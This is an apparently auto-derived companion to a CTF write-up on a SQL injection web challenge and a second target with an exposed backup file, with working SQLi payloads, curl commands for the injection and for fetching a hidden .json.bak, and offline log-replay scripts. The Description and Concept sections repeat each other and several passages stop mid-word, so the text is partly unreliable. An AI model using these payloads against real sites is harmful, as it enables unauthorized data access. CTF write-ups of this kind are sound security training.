# Day 19 Web Exploitation: "Query Me This" (SQL injection)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-F99F6696032705E4`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-19/web-day-03-sqli.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-19/web-day-03-sqli.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

"Ours" is the Game Master's own solved_by.at from each result.json. No first-solve board was saved for Day 19 (there is no docs/retro/day-19/first-bloods.md; only per-lane prediction* notes exist), so the last column says "not recorded" rather than guess. docs/retro/day-19/review.md records our own CORRECT times (above); in its "Behind the day's first" column the base lands at +9:15.4 — about nine minutes after our own earliest solve of the day (warmups base, ~09:00:03), which is what that column measures, not a gap to any other team (that is unknown here). The judge returned no incorrect in any of the three modes: every submitted answer was accepted. Every concrete value below — the endpoint names, the "Record NNNN" ids, the hidden directory, the backup filename — is variant-specific: it is what our targets served. The literal proof_ strings the targets handed back and the 32-hex flags

## Concept

"Ours" is the Game Master's own solved_by.at from each result.json. No first-solve board was saved for Day 19 (there is no docs/retro/day-19/first-bloods.md; only per-lane prediction* notes exist), so the last column says "not recorded" rather than guess. docs/retro/day-19/review.md records our own CORRECT times (above); in its "Behind the day's first" column the base lands at +9:15.4 — about nine minutes after our own earliest solve of the day (warmups base, ~09:00:03), which is what that column measures, not a gap to any other team (that is unknown here). The judge returned no incorrect in any of the three modes: every submitted answer was accepted. Every concrete value below — the endpoint names, the "Record NNNN" ids, the hidden directory, the backup filename — is variant-specific: it is what our targets served. The literal proof_ strings the targets handed back and the 32-hex flags

## Objective

Reproduce the documented solution for Day 19 Web Exploitation: "Query Me This" (SQL injection) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Fingerprint the app
- Find the injection context
- Read the proof
- The Mastery twist: one target was not SQL injection at all

## Tools

curl, python, strings, file

## Phases

### analysis: Fingerprint the app

The landing page (GET /) is a tiny "incident library" search app titled *Query Me This*, with a form: So the injectable surface is a GET parameter q on a search endpoint. The endpoint name is variant-specific: our base used /lookup, the Time Trial used /explore, and one Mastery target used /search — always read the form's action, never assume /lookup. A normal term confirms the baseline. GET /lookup?q=phishing returns exactly one result card ("Record 5659", variant-specific), so the term is bein

Documented artifact:
Search

**Expected:** returns exactly one result card ("Record 5659", variant-specific), so the term is being used in a filter.

### exploitation: Find the injection context

The decisive work is discovering *how* q is embedded. The saved log shows the payloads tried against the base target and how many result rows each returned (reproduced in section 8): Two things fall out of this: 1. The plain ' OR 1=1-- returns zero rows and an error-ish "The database is being mysterious." banner. That means a bare single-quote break-out does *not* balance the statement — there is extra syntax after the value that a lone ' leaves broken. 2. phish%')-- returns the phishing row. Th

Documented artifact:
') OR 1=1--

**Expected:** shows the payloads tried against the base target and how many result rows each returned (reproduced in section 8): Two things fall out of this: 1.

### analysis: Read the proof

GET /lookup?q=') OR 1=1-- (URL-encoded q=%27)%20OR%201%3D1--%20) returns four cards instead of one. The extra card is flagged restricted ("Private escalation", "Record 15312", variant-specific) and its body is the proof_ string. That literal string, trimmed, is the answer to proof-1. By hand with curl (the target is gone; this is the shape that was sent):

```bash
# URL-encode the payload; the trailing space in "-- " matters
curl -sG "$TARGET/lookup" --data-urlencode "q=') OR 1=1-- " | grep -o 'proof_[0-9a-f]\{32\}'
```

**Expected:** returns four cards instead of one.

### exploitation: The Mastery twist: one target was not SQL injection at all

The Mastery bundle's two targets were different applications: Target 2 (proof-2) was the same SQLi app under a /search endpoint, solved exactly as above with ') OR 1=1-- . Target 1 (proof-1) was a *different* app — a status page titled *Tiny Uptime* with no search form. There the proof came from directory/backup exposure, not SQLi: The lesson is in section 7: the lane name said "sqli", but the Mastery set mixed vulnerability classes, so each target has to be fingerprinted on its own.

```bash
curl -s "$TARGET/robots.txt"                 # Disallow: /archives-a7ba9/   (dir name variant-specific)
curl -s "$TARGET/archives-a7ba9/"            # open directory listing -> release-settings-*.json.bak
curl -s "$TARGET/archives-a7ba9/release-settings-92415c.json.bak"
# {"environment":"production","support_note":"proof_..."}  -> the proof is in support_note
```

### analysis: 8. Reproduce offline

The targets are gone, so "replay" means re-reading the saved evidence; never contact the hosts. None of the commands below write into the attempt folder, but if you want to run anything that might, copy the folder to a scratch dir first: Expected: phishing → 1 row, ' OR 1=1-- → 0 rows, ' OR '1'='1 → 3 rows, ') OR 1=1-- → 4 rows with restricted=True. To see the Mastery's backup-exposure target, grep the same log for the archives- listing and the .json.bak body: To read the shipped solver's SQLi l

```bash
cd ~/huntress-ctf
PY=.venv/bin/python
D=challenges/day-03/web-exploitation-day-03-sqli

# What was asked, and the live targets per mode (no proof values printed)
cat "$D/start.json"            | $PY -I -m json.tool | sed -n '1,40p'
cat "$D/time_trial/start.json" | $PY -I -c 'import sys,json;d=json.load(sys.stdin);print([t["url"] for t in d["targets"]])'
cat "$D/mastery/start.json"    | $PY -I -c 'import sys,json;d=json.load(sys.stdin);print([(q["id"],q.get("set")) for q in d["questions"]])'

# Replay the base target's payloads from the saved request/response log:
# which q value returned how many rows, and which revealed the restricted row
$PY -I - "$D/web_log.jsonl" <<'PYEOF'
import json, re, sys, urllib.parse
base = "694db3b4261deba739c47270c40ea1b41e1199762139a959"   # our base target host (variant-specific)
for line in open(sys.argv[1]):
    r = json.loads(line)
    if base in r["url"] and "/lookup" in r["url"]:
        q = urllib.parse.parse_qs(urllib.parse.urlparse(r["url"]).query).get("q", [""])[0]
        rows = len(re.findall(r"Record \d+", r["body"]))
        print(f"{q!r:20} rows={rows} restricted={'restricted' in r['body']}")
PYEOF
```

### analysis: 8. Reproduce offline (command 2)

The targets are gone, so "replay" means re-reading the saved evidence; never contact the hosts. None of the commands below write into the attempt folder, but if you want to run anything that might, copy the folder to a scratch dir first: Expected: phishing → 1 row, ' OR 1=1-- → 0 rows, ' OR '1'='1 → 3 rows, ') OR 1=1-- → 4 rows with restricted=True. To see the Mastery's backup-exposure target, grep the same log for the archives- listing and the .json.bak body: To read the shipped solver's SQLi l

```bash
grep -o '/archives-[a-z0-9]*/[^"]*' "$D/web_log.jsonl" | sort -u
```

### analysis: 8. Reproduce offline (command 3)

The targets are gone, so "replay" means re-reading the saved evidence; never contact the hosts. None of the commands below write into the attempt folder, but if you want to run anything that might, copy the folder to a scratch dir first: Expected: phishing → 1 row, ' OR 1=1-- → 0 rows, ' OR '1'='1 → 3 rows, ') OR 1=1-- → 4 rows with restricted=True. To see the Mastery's backup-exposure target, grep the same log for the archives- listing and the .json.bak body: To read the shipped solver's SQLi l

```bash
sed -n '1,45p' solvers/web/proof_hunt.py          # the six exploit shapes, sqli among them
grep -n 'SQLI_PAYLOADS' solvers/web/proof_hunt.py  # the ordered payload list, ') OR 1=1--  first
```

## Lessons Learned

- A lone single-quote break-out failed. ' OR 1=1-- returned zero rows because the value sits inside a
- Boolean-true alone is not enough — the comment matters. ' OR '1'='1 and ' OR 1=1 OR ' returned the
- Do not trust the lane name to pick the vulnerability. The "sqli" Mastery's Target 1 was a backup-exposure
- The web lane was slow to start on Day 19 and lost time to shared-attempt contention. The lane had no

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-19/web-day-03-sqli.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-19/web-day-03-sqli.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
